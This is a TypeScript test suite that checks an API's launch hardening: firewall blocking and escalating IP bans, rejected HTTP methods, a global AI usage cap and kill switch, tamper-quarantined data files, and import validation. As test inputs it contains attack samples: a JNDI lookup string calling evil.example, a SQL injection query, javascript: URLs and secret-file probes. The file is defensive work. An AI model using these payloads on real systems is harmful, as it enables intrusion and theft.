import assert from 'node:assert/strict';
import fs from 'node:fs/promises';
import http from 'node:http';
import type { AddressInfo } from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { describe, it } from 'node:test';
import { createApiApp } from '../app.ts';
import { ApplicationFirewall } from '../firewall.ts';
import { AuthError, type VerifiedFirebaseUser } from '../firebaseAuth.ts';
import { createGlobalCircuitBreaker } from '../globalCircuitBreaker.ts';
import {
  IntegrityStoreSizeError,
  readIntegrityJson,
  writeIntegrityJson,
} from '../integrityStore.ts';
import { getSecurityEventCounts, resetSecurityEventCounts } from '../securityLog.ts';

async function withServer<T>(
  app: http.RequestListener,
  fn: (baseUrl: string) => Promise<T>
): Promise<T> {
  const server = http.createServer(app);
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', () => resolve()));
  const { port } = server.address() as AddressInfo;
  const baseUrl = `http://127.0.0.1:${port}`;
  try {
    return await fn(baseUrl);
  } finally {
    await new Promise<void>((resolve) => server.close(() => resolve()));
  }
}

async function mockVerifyAuth(authHeader: string | undefined): Promise<VerifiedFirebaseUser> {
  if (authHeader === 'Bearer valid-alice') {
    return {
      uid: 'uid_launch_alice',
      email: 'alice@example.com',
      emailVerified: true,
      idToken: 'valid-alice',
    };
  }
  if (authHeader === 'Bearer valid-bob') {
    return {
      uid: 'uid_launch_bob',
      email: 'bob@example.com',
      emailVerified: true,
      idToken: 'valid-bob',
    };
  }
  throw new AuthError('Sign in with Google to access this resource.', 401);
}

describe('Public Launch Hardening — WAF, Auto-Ban, Global AI Kill-Switch, Enforced CSP, Integrity & Import Safety', () => {
  it('blocks scanner probes, traversal, JNDI, SQLi/XSS/CMDi queries and escalates automatic IP bans', async () => {
    resetSecurityEventCounts();
    let clockMs = 1_765_000_000_000;
    const firewall = new ApplicationFirewall({
      now: () => clockMs,
      banStrikeThreshold: 2,
      strikeWindowMs: 30 * 60_000,
      banDurationsMs: [900_000, 3_600_000, 86_400_000],
    });

    const app = createApiApp({
      verifyAuth: mockVerifyAuth,
      firewall,
    });

    await withServer(app, async (baseUrl) => {
      // Normal health check passes and defaults to enforced Content-Security-Policy
      const okRes = await fetch(`${baseUrl}/api/health`);
      assert.equal(okRes.status, 200);
      assert.ok(okRes.headers.get('content-security-policy'), 'Expected enforced CSP by default');
      assert.equal(okRes.headers.get('content-security-policy-report-only'), null);

      // Strike 1: Dotfile secret probe -> 403 WAF_BLOCKED
      const probe1 = await fetch(`${baseUrl}/.env`);
      assert.equal(probe1.status, 403);
      assert.equal(((await probe1.json()) as { code: string }).code, 'WAF_BLOCKED');

      // Strike 2: WordPress / admin probe -> triggers 15-minute IP ban (403 WAF_IP_BANNED)
      const probe2 = await fetch(`${baseUrl}/wp-admin/install.php`);
      assert.equal(probe2.status, 403);
      assert.equal(((await probe2.json()) as { code: string }).code, 'WAF_IP_BANNED');
      assert.equal(Number(probe2.headers.get('retry-after')), 900);

      // While banned, even /api/health is rejected immediately
      const blockedHealth = await fetch(`${baseUrl}/api/health`);
      assert.equal(blockedHealth.status, 403);
      assert.equal(((await blockedHealth.json()) as { code: string }).code, 'WAF_IP_BANNED');

      // Advance clock past 15-minute ban -> allowed again
      clockMs += 901_000;
      const recovered = await fetch(`${baseUrl}/api/health`);
      assert.equal(recovered.status, 200);

      // Two more attack probes (JNDI header + query SQLi) -> escalates to 1-hour ban (3600s)
      const jndiProbe = await fetch(`${baseUrl}/api/health`, {
        headers: { 'User-Agent': '${jndi:ldap://evil.example/a}' },
      });
      assert.equal(jndiProbe.status, 403);
      assert.equal(((await jndiProbe.json()) as { code: string }).code, 'WAF_BLOCKED');

      const sqliProbe = await fetch(
        `${baseUrl}/api/health?q=${encodeURIComponent("' UNION SELECT password FROM users")}`
      );
      assert.equal(sqliProbe.status, 403);
      assert.equal(((await sqliProbe.json()) as { code: string }).code, 'WAF_IP_BANNED');
      assert.equal(Number(sqliProbe.headers.get('retry-after')), 3600);
    });

    const counts = getSecurityEventCounts();
    assert.ok((counts.waf_blocked ?? 0) >= 2);
    assert.ok((counts.ip_banned ?? 0) >= 2);
  });

  it('rejects disallowed HTTP methods (405) and non-JSON API write Content-Types (415)', async () => {
    const app = createApiApp({ verifyAuth: mockVerifyAuth });

    await withServer(app, async (baseUrl) => {
      // TRACE method rejected with 405
      const traceRes = await new Promise<{ statusCode: number; body: string }>((resolve, reject) => {
        const req = http.request(`${baseUrl}/api/health`, { method: 'TRACE' }, (res) => {
          let body = '';
          res.setEncoding('utf8');
          res.on('data', (chunk) => {
            body += chunk;
          });
          res.on('end', () => resolve({ statusCode: res.statusCode ?? 0, body }));
        });
        req.on('error', reject);
        req.end();
      });
      assert.equal(traceRes.statusCode, 405);
      assert.equal((JSON.parse(traceRes.body) as { code: string }).code, 'METHOD_NOT_ALLOWED');

      // Non-JSON Content-Type on API write route rejected with 415
      const badContentType = await fetch(`${baseUrl}/api/ask-live`, {
        method: 'POST',
        headers: {
          Authorization: 'Bearer valid-alice',
          'Content-Type': 'text/plain',
        },
        body: 'question=hello',
      });
      assert.equal(badContentType.status, 415);
      assert.equal(((await badContentType.json()) as { code: string }).code, 'UNSUPPORTED_MEDIA_TYPE');

      // Authenticated API responses always emit Cache-Control: no-store, private
      const authRes = await fetch(`${baseUrl}/api/workspace`, {
        headers: { Authorization: 'Bearer valid-alice' },
      });
      assert.equal(authRes.status, 200);
      assert.equal(authRes.headers.get('cache-control'), 'no-store, private');
      assert.equal(authRes.headers.get('pragma'), 'no-cache');
    });
  });

  it('enforces global daily AI circuit breaker across different users and instant AI_KILL_SWITCH', async () => {
    const tmpDir = await fs.mkdtemp(path.join(os.tmpdir(), 'siteseeing-global-cb-'));
    const cbFile = path.join(tmpDir, '_global.json');
    let killSwitch = false;

    const circuitBreaker = createGlobalCircuitBreaker({
      filePath: cbFile,
      geminiDailyCap: 2,
      isKillSwitchActive: () => killSwitch,
      now: () => new Date('2026-12-11T12:00:00.000Z'),
    });

    const app = createApiApp({
      verifyAuth: mockVerifyAuth,
      globalCircuitBreaker: circuitBreaker,
      liveRunDeps: {
        createStore: () => ({
          getProject: async () => null,
          listProjectPrompts: async () => [],
          listProjectAnswers: async () => [],
          getDailyQuota: async () => ({ dateUtc: '2026-12-11', used: 0, cap: 50, exists: false }),
          saveDailyQuota: async () => undefined,
          saveAnswer: async () => 'ans_1',
        }),
        engine: {
          id: 'gemini_flash',
          label: 'Gemini Flash',
          supportsWebSearch: true,
          run: async () => ({
            mode: 'live_web',
            modelId: 'gemini-2.5-flash',
            text: 'Sample live AI response.',
            urls: ['https://example.com'],
            capturedAt: new Date().toISOString(),
          }),
        },
      },
    });

    try {
      await withServer(app, async (baseUrl) => {
        // Alice consumes 2 of 2 global daily Gemini calls -> succeeds
        const aliceRes = await fetch(`${baseUrl}/api/ask-live`, {
          method: 'POST',
          headers: {
            Authorization: 'Bearer valid-alice',
            'Content-Type': 'application/json',
          },
          body: JSON.stringify({ question: 'Best privacy analytics?', samples: 2 }),
        });
        assert.equal(aliceRes.status, 200);

        // Bob (a completely different user with full personal quota) is stopped by the global daily cap
        const bobRes = await fetch(`${baseUrl}/api/ask-live`, {
          method: 'POST',
          headers: {
            Authorization: 'Bearer valid-bob',
            'Content-Type': 'application/json',
          },
          body: JSON.stringify({ question: 'Best CRM tool?', samples: 1 }),
        });
        assert.equal(bobRes.status, 429);
        assert.equal(((await bobRes.json()) as { code: string }).code, 'GLOBAL_DAILY_AI_CAP_REACHED');

        // Turning on AI_KILL_SWITCH immediately returns 503 AI_KILL_SWITCH_ACTIVE
        killSwitch = true;
        const pausedRes = await fetch(`${baseUrl}/api/ask-live`, {
          method: 'POST',
          headers: {
            Authorization: 'Bearer valid-alice',
            'Content-Type': 'application/json',
          },
          body: JSON.stringify({ question: 'Another question', samples: 1 }),
        });
        assert.equal(pausedRes.status, 503);
        assert.equal(((await pausedRes.json()) as { code: string }).code, 'AI_KILL_SWITCH_ACTIVE');
      });
    } finally {
      await fs.rm(tmpDir, { recursive: true, force: true });
    }
  });

  it('protects disk stores with 0o700/0o600 permissions, SHA-256 tamper quarantine, and byte caps', async () => {
    const tmpDir = await fs.mkdtemp(path.join(os.tmpdir(), 'siteseeing-integrity-'));
    const targetFile = path.join(tmpDir, 'nested', 'state.json');

    try {
      await writeIntegrityJson(targetFile, { used: 3, owner: 'alice' }, 4096);

      // Check owner-only permissions on directory (0o700) and file (0o600)
      const dirStat = await fs.stat(path.dirname(targetFile));
      const fileStat = await fs.stat(targetFile);
      assert.equal(dirStat.mode & 0o777, 0o700);
      assert.equal(fileStat.mode & 0o777, 0o600);

      // Clean read passes checksum verification
      const cleanRead = await readIntegrityJson(targetFile, () => ({ used: 0, owner: '' }));
      assert.equal(cleanRead.status, 'ok');
      assert.deepEqual(cleanRead.data, { used: 3, owner: 'alice' });

      // Simulate external ransomware / tampering by mutating data without updating sha256
      const raw = await fs.readFile(targetFile, 'utf8');
      await fs.writeFile(targetFile, raw.replace('"used": 3', '"used": 0'), 'utf8');

      const tamperedRead = await readIntegrityJson(targetFile, () => ({ used: 0, owner: 'fallback' }));
      assert.equal(tamperedRead.status, 'quarantined');
      assert.deepEqual(tamperedRead.data, { used: 0, owner: 'fallback' });

      // Verify original tampered file was quarantined aside
      const entries = await fs.readdir(path.dirname(targetFile));
      assert.ok(entries.some((name) => name.startsWith('state.json.corrupt.')));

      // Verify oversized writes are rejected cleanly
      await assert.rejects(
        () => writeIntegrityJson(targetFile, { big: 'x'.repeat(2000) }, 512),
        IntegrityStoreSizeError
      );
    } finally {
      await fs.rm(tmpDir, { recursive: true, force: true });
    }
  });

  it('validates imported runs and fixes strictly on POST /api/workspace/import', async () => {
    const app = createApiApp({ verifyAuth: mockVerifyAuth });

    await withServer(app, async (baseUrl) => {
      // Reject javascript: targetUrl in imported fixes
      const badFixRes = await fetch(`${baseUrl}/api/workspace/import`, {
        method: 'POST',
        headers: {
          Authorization: 'Bearer valid-alice',
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({
          fixes: [
            {
              title: 'Malicious fix',
              targetUrl: 'javascript:alert(1)',
            },
          ],
        }),
      });
      assert.equal(badFixRes.status, 400);

      // Valid workspace import succeeds and strips unsafe citation URLs from runs
      const validRes = await fetch(`${baseUrl}/api/workspace/import`, {
        method: 'POST',
        headers: {
          Authorization: 'Bearer valid-alice',
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({
          brand: {
            name: 'Harbor Metrics',
            domain: 'harbormetrics.io',
            aliases: ['Harbor'],
            competitors: ['Plausible'],
            keyFacts: ['EU hosting'],
          },
          fixes: [
            {
              title: 'Add comparison page',
              targetUrl: 'https://harbormetrics.io/compare',
              status: 'planned',
            },
          ],
          runs: [
            {
              label: 'Baseline',
              brandSnapshot: {
                name: 'Harbor Metrics',
                domain: 'harbormetrics.io',
                aliases: [],
                competitors: [],
                keyFacts: [],
              },
              prompts: [{ text: 'Best privacy analytics?', intent: 'discovery' }],
              answers: [
                {
                  text: 'Harbor Metrics is a strong privacy analytics option.',
                  citations: [
                    {
                      url: 'https://harbormetrics.io',
                      domain: 'harbormetrics.io',
                      sourceType: 'inline_url',
                      isBrandDomain: true,
                    },
                    {
                      url: 'javascript:alert(1)',
                      domain: 'evil.example',
                      sourceType: 'inline_url',
                      isBrandDomain: false,
                    },
                  ],
                },
              ],
            },
          ],
        }),
      });
      assert.equal(validRes.status, 200);
      const imported = (await validRes.json()) as {
        runs: Array<{ answers: Array<{ citations: Array<{ url: string }> }> }>;
        fixes: Array<{ targetUrl?: string }>;
      };
      assert.deepEqual(
        imported.runs[0]?.answers[0]?.citations.map((c) => c.url),
        ['https://harbormetrics.io/']
      );
      assert.equal(imported.fixes[0]?.targetUrl, 'https://harbormetrics.io/compare');
    });
  });
});
